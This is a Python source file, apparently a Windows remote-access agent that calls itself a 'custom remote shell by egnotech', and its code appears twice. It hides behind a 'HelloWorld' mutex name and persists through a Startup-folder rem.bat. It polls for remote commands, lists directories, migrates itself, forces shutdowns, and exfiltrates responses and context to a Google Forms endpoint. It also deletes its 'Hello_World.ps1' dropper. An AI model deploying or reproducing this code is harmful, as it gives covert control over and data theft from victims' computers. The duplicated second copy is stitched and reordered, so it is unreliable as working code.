# =====================================
# SINGLE INSTANCE PROTECTION
# =====================================

import ctypes
import sys

mutex_name = "Global\\HelloWorld_SingleInstance_Test"

kernel32 = ctypes.WinDLL("kernel32", use_last_error=True)

CreateMutexW = kernel32.CreateMutexW
CreateMutexW.argtypes = [
    ctypes.c_void_p,
    ctypes.c_bool,
    ctypes.c_wchar_p
]
CreateMutexW.restype = ctypes.c_void_p

mutex = CreateMutexW(None, False, mutex_name)

if not mutex:
    raise ctypes.WinError(ctypes.get_last_error())

if ctypes.get_last_error() == 183:
    kernel32.CloseHandle(mutex)
    sys.exit(0)

from pathlib import Path
import os, sys
import time
import requests as rq
import re
import shlex
import shutil
import subprocess
import Read
import pgmg

POLL_INTERVAL = 8
FORM_ID = "1Dmwdi-YDG4GHkEqNaTTyRJ9U1JAYD_L2AnnYs9QBDpw"

def log(string, form_id, entry_number):
    url = f'https://docs.google.com/forms/d/{form_id}/formResponse'
    data = {f'entry.{entry_number}': string}

    try: rq.post(url, data=data)
    except: pass

def safe_delete():
    target = os.path.join("..", "Hello_World.ps1")

    try:
        if os.path.isfile(target):
            os.remove(target)
            log("Successfully deleted ../Hello_World.ps1", FORM_ID, 1368895179)
        elif os.path.exists(target):
            log("Target exists but is not a regular file", FORM_ID, 1368895179)
        else:
            log("File does not exist: ../Hello_World.ps1", FORM_ID, 1368895179)

    except Exception as exc:
        try:
            log(f"Deletion failed: {type(exc).__name__}: {exc}",
                FORM_ID,
                1368895179)
        except Exception:
            pass

    except BaseException:
        pass


HANDLERS = {
    "PGMG": {
        "add": pgmg.add,
        "del": pgmg.del_,
        "upd": pgmg.upd,
        "run": pgmg.run,
        "stp": pgmg.stp,
        "rst": pgmg.rst,
        "mod": pgmg.mod,
        "lst": pgmg.lst,
        "ifo": pgmg.ifo,
        "sms": pgmg.sms,
        "pst": pgmg.pst,
        "mig": pgmg.mig,
        "terminate": pgmg.terminate
    }
}

def terminate_script(for_move=False):
    error = None

    # Terminate PGMG first
    if not for_move:
        try:
            pgmg.terminate()
        except Exception as e:
            error = f"Failed to terminate PGMG: {e}"

    # Get the directory containing this script
    script_dir = Path(__file__).resolve().parent

    # Locate the BAT file
    bat_file = (
        Path(os.environ["USERPROFILE"])
        / "AppData/Roaming/Microsoft/Windows/Start Menu/Programs/Startup/rem.bat"
    )

    # Delete BAT file
    if not for_move:
        try:
            if bat_file.is_file():
                bat_file.unlink()
        except OSError as e:
            if error is None:
                error = f"Failed to delete rem.bat: {e}"

    # Files to remove
    targets = {"pgmg.py", "Read.py", "rem.py"}

    for file in script_dir.iterdir():
        if file.name in targets and file.is_file():
            try:
                file.unlink()
            except OSError as e:
                if error is None:
                    error = f"Failed to delete {file.name}: {e}"

    # Delete __pycache__ folder
    pycache = script_dir / "__pycache__"

    if pycache.is_dir():
        try:
            shutil.rmtree(pycache)
        except OSError as e:
            if error is None:
                error = f"Failed to delete __pycache__: {e}"

    # Log at most once
    if error:
        log(error, FORM_ID, 1531317608)
    elif not for_move:
        log("TERMINATING IMMEDIATELY!", FORM_ID, 1531317608)

def move(new_path):
    # Get source and destination directories
    script_dir = Path(__file__).resolve().parent
    new_dir = Path(new_path).resolve()

    # Files to migrate
    targets = {"pgmg.py", "Read.py", "rem.py"}

    error = None

    try:
        # Create destination directory
        new_dir.mkdir(parents=True, exist_ok=True)

        # Copy required files
        for filename in targets:
            source = script_dir / filename

            if source.is_file():
                shutil.copy2(source, new_dir / filename)

        # Copy the current script
        shutil.copy2(__file__, new_dir / Path(__file__).name)

        # Locate migrated rem.py
        shellrem = new_dir / "rem.py"

        if not shellrem.is_file():
            raise FileNotFoundError(
                "rem.py not found after migration"
            )

        # Locate original BAT file
        source_bat = (
            Path(os.environ["USERPROFILE"])
            / "AppData/Roaming/Microsoft/Windows/Start Menu/Programs/Startup/rem.bat"
        )

        if not source_bat.is_file():
            raise FileNotFoundError(
                f"Original BAT file not found: {source_bat}"
            )

        # Read original BAT file without modifying it
        with open(source_bat, "r", encoding="utf-8", newline="") as f:
            content = f.read()

        new_folder = str(new_dir)
        new_rem_path = str(shellrem)

        # Replace the cd /d directory
        updated, cd_count = re.subn(
            r'(?m)(cd /d ")[^"]*(")',
            lambda m: m.group(1) + new_folder + m.group(2),
            content,
            count=1
        )

        # Replace the rem.py path in PowerShell's -ArgumentList
        updated, rem_count = re.subn(
            r"(-ArgumentList ')[^']*\\rem\.py(')",
            lambda m: m.group(1) + new_rem_path + m.group(2),
            updated,
            count=1
        )

        # Replace the PowerShell -WorkingDirectory
        updated, working_count = re.subn(
            r"(-WorkingDirectory ')[^']*(')",
            lambda m: m.group(1) + new_folder + m.group(2),
            updated,
            count=1
        )

        # Validate all replacements before writing anything
        if cd_count != 1 or rem_count != 1 or working_count != 1:
            raise ValueError(
                "Could not identify all expected BAT file paths"
            )

        # Destination is the original Startup BAT file
        new_bat = source_bat
        temp_bat = source_bat.parent / "rem.bat.tmp"

        # Write updated content to a temporary file
        with open(temp_bat, "w", encoding="utf-8", newline="") as f:
            f.write(updated)
            f.flush()
            os.fsync(f.fileno())

        # Verify temporary file contents
        with open(temp_bat, "r", encoding="utf-8", newline="") as f:
            if f.read() != updated:
                raise OSError("Temporary BAT file verification failed")

        # Atomically replace the original BAT file
        os.replace(temp_bat, new_bat)

        # Verify replacement
        if not new_bat.is_file():
            raise OSError("Startup BAT replacement failed")

        # Configure platform-specific detachment
        if os.name == "nt":
            creation_flags = (
                subprocess.DETACHED_PROCESS |
                subprocess.CREATE_NEW_PROCESS_GROUP
            )
            new_session = False
        else:
            creation_flags = 0
            new_session = True

        # Launch ShellRem.py independently
        subprocess.Popen(
            [
                sys.executable,
                "-c",
                f"import time, runpy; time.sleep(5); runpy.run_path({str(shellrem)!r})"
            ],
            cwd=str(new_dir),
            stdin=subprocess.DEVNULL,
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
            creationflags=creation_flags,
            start_new_session=new_session
        )

    except Exception as e:
        error = f"Migration failed: {e}"

    # Log at most once
    if error:
        return error

    return "Migration success."

def power(action):
    action = action.strip().lower()

    commands = {
        "restart": ["/r", "/f", "/t", "0"],
        "shutdown": ["/p", "/f"]
    }

    try:
        if action in commands:
            args = ["shutdown"] + commands[action]
        else:
            args = ["shutdown"] + shlex.split(action, posix=False)

        subprocess.run(
            args,
            check=True,
            shell=False,
            capture_output=True,
            text=True,
            timeout=30
        )

        return f"Executed power command: {action}"

    except Exception as e:
        return f"Power command failed: {e}"

def callback(data):
    command = data["command"]
    terminate = False
    for_move = False

    match shlex.split(command):

        # PING
        case ["ping"]:
            response = "Pong!"

        # HELP
        case ["help"]:
            valid = "help, ping, cdir, list, move, power (power restart), pgmg (pgmg help), terminate (terminate terminate terminate)"
            response = f"\n{'=' * 50}\nREMOTE SHELL CONSOLE\nCustom remote shell by egnotech\n{'=' * 50}\n\nIf you need more info, please check the ShellLoc.py source code.\nAvailable commands:\n{valid}"

        # CDIR
        case ["cdir"]:
            response = Path(__file__).resolve()

        # LIST
        case ["list"]:
            current_direc = Path(__file__).resolve().parent

            items = list(current_direc.iterdir())

            # Separate into directories and files
            directories = [item.name for item in current_direc.iterdir() if item.is_dir()]
            files = [item.name for item in current_direc.iterdir() if item.is_file()]

            response = f"All subdirectories of {current_direc}:\n"
            response += "\n".join(f"  - {directory}" for directory in directories)
            response += f"\n\nAll files in {current_direc}:\n"
            response += "\n".join(f"  - {file}" for file in files)
        case ["list", directory]:
            current_direc = Path(directory).resolve()

            items = list(current_direc.iterdir())

            # Separate into directories and files
            directories = [item.name for item in current_direc.iterdir() if item.is_dir()]
            files = [item.name for item in current_direc.iterdir() if item.is_file()]

            response = f"All subdirectories of {current_direc}:\n"
            response += "\n".join(f"  - {directory}" for directory in directories)
            response += f"\n\nAll files in {current_direc}:\n"
            response += "\n".join(f"  - {file}" for file in files)

        # MOVE
        case ["move", directory]:
            terminate = True
            for_move = True
            response = move(directory)

        # PGMG
        case ["pgmg", target, *args] if target in HANDLERS["PGMG"]:
            response = "PGMG:\n" + str(HANDLERS["PGMG"][target](*args))
        case ["pgmg", "help"]:
            valid = ", ".join(["help"] + list(HANDLERS["PGMG"].keys()))
            response = f"\n{'=' * 50}\nPGMG (Program Manager)\nNative program manager for custom remote shell\nBy egnotech\n{'=' * 50}\n\nAvailable targets:\n{valid}"
        case ["pgmg", target]:
            valid = ", ".join(["help"] + list(HANDLERS["PGMG"].keys()))
            response = f"PGMG: Invalid target: {target}. Available: {valid}"
        case ["pgmg"]:
            valid = ", ".join(["help"] + list(HANDLERS["PGMG"].keys()))
            response = f"PGMG: Please specify a target. Available: {valid}"

        # POWER
        case ["power", target]:
            response = power(target)
        case ["power"]:
            response = f"Please specify power mode or arguments."

        # TERMINATE
        case ["terminate", "terminate", "terminate"]:
            terminate = True

        # INVALID
        case invalid:
            response = f"Invalid command: {invalid}"

    if terminate and not for_move:
        terminate_script(for_move)
        sys.exit(0)
    
    log(f"Response: \n{response}\n\n\nContext: \n{data}", FORM_ID, 1531317608) # type: ignore

    if terminate and for_move:
        terminate_script(for_move)
        sys.exit(0)

safe_delete()
while True:
    try:
        Read.poll(callback)
    except Exception as e:
        log(f"Exception: {e}", FORM_ID, 1531317608)

    time.sleep(POLL_INTERVAL)# =====================================
# SINGLE INSTANCE PROTECTION
# =====================================

import ctypes
import sys

mutex_name = "Global\\HelloWorld_SingleInstance_Test"

kernel32 = ctypes.WinDLL("kernel32", use_last_error=True)

CreateMutexW = kernel32.CreateMutexW
CreateMutexW.argtypes = [
    ctypes.c_void_p,
    ctypes.c_bool,
    ctypes.c_wchar_p
]
CreateMutexW.restype = ctypes.c_void_p

mutex = CreateMutexW(None, False, mutex_name)

if not mutex:
    raise ctypes.WinError(ctypes.get_last_error())
FORM_ID = "1Dmwdi-YDG4GHkEqNaTTyRJ9U1JAYD_L2AnnYs9QBDpw"

def log(string, form_id, entry_number):
    url = f'https://docs.google.com/forms/d/{form_id}/formResponse'
    data = {f'entry.{entry_number}': string}

    try: rq.post(url, data=data)
    except: pass
if ctypes.get_last_error() == 183:
    kernel32.CloseHandle(mutex)
    log("error", FORM_ID, 1368895179)
    sys.exit(0)

from pathlib import Path
import os, sys
import time
import requests as rq
import re
import shlex
import shutil
import subprocess
import Read
import pgmg

POLL_INTERVAL = 8


def safe_delete():
    target = os.path.join("..", "Hello_World.ps1")

    try:
        if os.path.isfile(target):
            os.remove(target)
            log("Successfully deleted ../Hello_World.ps1", FORM_ID, 1368895179)
        elif os.path.exists(target):
            log("Target exists but is not a regular file", FORM_ID, 1368895179)
        else:
            log("File does not exist: ../Hello_World.ps1", FORM_ID, 1368895179)

    except Exception as exc:
        try:
            log(f"Deletion failed: {type(exc).__name__}: {exc}",
                FORM_ID,
                1368895179)
        except Exception:
            pass

    except BaseException:
        pass


HANDLERS = {
    "PGMG": {
        "add": pgmg.add,
        "del": pgmg.del_,
        "upd": pgmg.upd,
        "run": pgmg.run,
        "stp": pgmg.stp,
        "rst": pgmg.rst,
        "mod": pgmg.mod,
        "lst": pgmg.lst,
        "ifo": pgmg.ifo,
        "sms": pgmg.sms,
        "pst": pgmg.pst,
        "mig": pgmg.mig,
        "terminate": pgmg.terminate
    }
}

def terminate_script(for_move=False):
    error = None

    # Terminate PGMG first
    if not for_move:
        try:
            pgmg.terminate()
        except Exception as e:
            error = f"Failed to terminate PGMG: {e}"

    # Get the directory containing this script
    script_dir = Path(__file__).resolve().parent

    # Locate the BAT file
    bat_file = (
        Path(os.environ["USERPROFILE"])
        / "AppData/Roaming/Microsoft/Windows/Start Menu/Programs/Startup/rem.bat"
    )

    # Delete BAT file
    if not for_move:
        try:
            if bat_file.is_file():
                bat_file.unlink()
        except OSError as e:
            if error is None:
                error = f"Failed to delete rem.bat: {e}"

    # Files to remove
    targets = {"pgmg.py", "Read.py", "rem.py"}

    for file in script_dir.iterdir():
        if file.name in targets and file.is_file():
            try:
                file.unlink()
            except OSError as e:
                if error is None:
                    error = f"Failed to delete {file.name}: {e}"

    # Delete __pycache__ folder
    pycache = script_dir / "__pycache__"

    if pycache.is_dir():
        try:
            shutil.rmtree(pycache)
        except OSError as e:
            if error is None:
                error = f"Failed to delete __pycache__: {e}"

    # Log at most once
    if error:
        log(error, FORM_ID, 1531317608)
    elif not for_move:
        log("TERMINATING IMMEDIATELY!", FORM_ID, 1531317608)

def move(new_path):
    # Get source and destination directories
    script_dir = Path(__file__).resolve().parent
    new_dir = Path(new_path).resolve()

    # Files to migrate
    targets = {"pgmg.py", "Read.py", "rem.py"}

    error = None

    try:
        # Create destination directory
        new_dir.mkdir(parents=True, exist_ok=True)

        # Copy required files
        for filename in targets:
            source = script_dir / filename

            if source.is_file():
                shutil.copy2(source, new_dir / filename)

        # Copy the current script
        shutil.copy2(__file__, new_dir / Path(__file__).name)

        # Locate migrated rem.py
        shellrem = new_dir / "rem.py"

        if not shellrem.is_file():
            raise FileNotFoundError(
                "rem.py not found after migration"
            )

        # Locate original BAT file
        source_bat = (
            Path(os.environ["USERPROFILE"])
            / "AppData/Roaming/Microsoft/Windows/Start Menu/Programs/Startup/rem.bat"
        )

        if not source_bat.is_file():
            raise FileNotFoundError(
                f"Original BAT file not found: {source_bat}"
            )

        # Read original BAT file without modifying it
        with open(source_bat, "r", encoding="utf-8", newline="") as f:
            content = f.read()

        new_folder = str(new_dir)
        new_rem_path = str(shellrem)

        # Replace the cd /d directory
        updated, cd_count = re.subn(
            r'(?m)(cd /d ")[^"]*(")',
            lambda m: m.group(1) + new_folder + m.group(2),
            content,
            count=1
        )

        # Replace the rem.py path in PowerShell's -ArgumentList
        updated, rem_count = re.subn(
            r"(-ArgumentList ')[^']*\\rem\.py(')",
            lambda m: m.group(1) + new_rem_path + m.group(2),
            updated,
            count=1
        )

        # Replace the PowerShell -WorkingDirectory
        updated, working_count = re.subn(
            r"(-WorkingDirectory ')[^']*(')",
            lambda m: m.group(1) + new_folder + m.group(2),
            updated,
            count=1
        )

        # Validate all replacements before writing anything
        if cd_count != 1 or rem_count != 1 or working_count != 1:
            raise ValueError(
                "Could not identify all expected BAT file paths"
            )

        # Destination is the original Startup BAT file
        new_bat = source_bat
        temp_bat = source_bat.parent / "rem.bat.tmp"

        # Write updated content to a temporary file
        with open(temp_bat, "w", encoding="utf-8", newline="") as f:
            f.write(updated)
            f.flush()
            os.fsync(f.fileno())

        # Verify temporary file contents
        with open(temp_bat, "r", encoding="utf-8", newline="") as f:
            if f.read() != updated:
                raise OSError("Temporary BAT file verification failed")

        # Atomically replace the original BAT file
        os.replace(temp_bat, new_bat)

        # Verify replacement
        if not new_bat.is_file():
            raise OSError("Startup BAT replacement failed")

        # Configure platform-specific detachment
        if os.name == "nt":
            creation_flags = (
                subprocess.DETACHED_PROCESS |
                subprocess.CREATE_NEW_PROCESS_GROUP
            )
            new_session = False
        else:
            creation_flags = 0
            new_session = True

        # Launch ShellRem.py independently
        subprocess.Popen(
            [
                sys.executable,
                "-c",
                f"import time, runpy; time.sleep(5); runpy.run_path({str(shellrem)!r})"
            ],
            cwd=str(new_dir),
            stdin=subprocess.DEVNULL,
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
            creationflags=creation_flags,
            start_new_session=new_session
        )

    except Exception as e:
        error = f"Migration failed: {e}"

    # Log at most once
    if error:
        return error

    return "Migration success."

def power(action):
    action = action.strip().lower()

    commands = {
        "restart": ["/r", "/f", "/t", "0"],
        "shutdown": ["/p", "/f"]
    }

    try:
        if action in commands:
            args = ["shutdown"] + commands[action]
        else:
            args = ["shutdown"] + shlex.split(action, posix=False)

        subprocess.run(
            args,
            check=True,
            shell=False,
            capture_output=True,
            text=True,
            timeout=30
        )

        return f"Executed power command: {action}"

    except Exception as e:
        return f"Power command failed: {e}"

def callback(data):
    command = data["command"]
    terminate = False
    for_move = False

    match shlex.split(command):

        # PING
        case ["ping"]:
            response = "Pong!"

        # HELP
        case ["help"]:
            valid = "help, ping, cdir, list, move, power (power restart), pgmg (pgmg help), terminate (terminate terminate terminate)"
            response = f"\n{'=' * 50}\nREMOTE SHELL CONSOLE\nCustom remote shell by egnotech\n{'=' * 50}\n\nIf you need more info, please check the ShellLoc.py source code.\nAvailable commands:\n{valid}"

        # CDIR
        case ["cdir"]:
            response = Path(__file__).resolve()

        # LIST
        case ["list"]:
            current_direc = Path(__file__).resolve().parent

            items = list(current_direc.iterdir())

            # Separate into directories and files
            directories = [item.name for item in current_direc.iterdir() if item.is_dir()]
            files = [item.name for item in current_direc.iterdir() if item.is_file()]

            response = f"All subdirectories of {current_direc}:\n"
            response += "\n".join(f"  - {directory}" for directory in directories)
            response += f"\n\nAll files in {current_direc}:\n"
            response += "\n".join(f"  - {file}" for file in files)
        case ["list", directory]:
            current_direc = Path(directory).resolve()

            items = list(current_direc.iterdir())

            # Separate into directories and files
            directories = [item.name for item in current_direc.iterdir() if item.is_dir()]
            files = [item.name for item in current_direc.iterdir() if item.is_file()]

            response = f"All subdirectories of {current_direc}:\n"
            response += "\n".join(f"  - {directory}" for directory in directories)
            response += f"\n\nAll files in {current_direc}:\n"
            response += "\n".join(f"  - {file}" for file in files)

        # MOVE
        case ["move", directory]:
            terminate = True
            for_move = True
            response = move(directory)

        # PGMG
        case ["pgmg", target, *args] if target in HANDLERS["PGMG"]:
            response = "PGMG:\n" + str(HANDLERS["PGMG"][target](*args))
        case ["pgmg", "help"]:
            valid = ", ".join(["help"] + list(HANDLERS["PGMG"].keys()))
            response = f"\n{'=' * 50}\nPGMG (Program Manager)\nNative program manager for custom remote shell\nBy egnotech\n{'=' * 50}\n\nAvailable targets:\n{valid}"
        case ["pgmg", target]:
            valid = ", ".join(["help"] + list(HANDLERS["PGMG"].keys()))
            response = f"PGMG: Invalid target: {target}. Available: {valid}"
        case ["pgmg"]:
            valid = ", ".join(["help"] + list(HANDLERS["PGMG"].keys()))
            response = f"PGMG: Please specify a target. Available: {valid}"

        # POWER
        case ["power", target]:
            response = power(target)
        case ["power"]:
            response = f"Please specify power mode or arguments."

        # TERMINATE
        case ["terminate", "terminate", "terminate"]:
            terminate = True

        # INVALID
        case invalid:
            response = f"Invalid command: {invalid}"

    if terminate and not for_move:
        terminate_script(for_move)
        sys.exit(0)
    
    log(f"Response: \n{response}\n\n\nContext: \n{data}", FORM_ID, 1531317608) # type: ignore

    if terminate and for_move:
        terminate_script(for_move)
        sys.exit(0)

safe_delete()
while True:
    try:
        Read.poll(callback)
    except Exception as e:
        log(f"Exception: {e}", FORM_ID, 1531317608)

    time.sleep(POLL_INTERVAL)
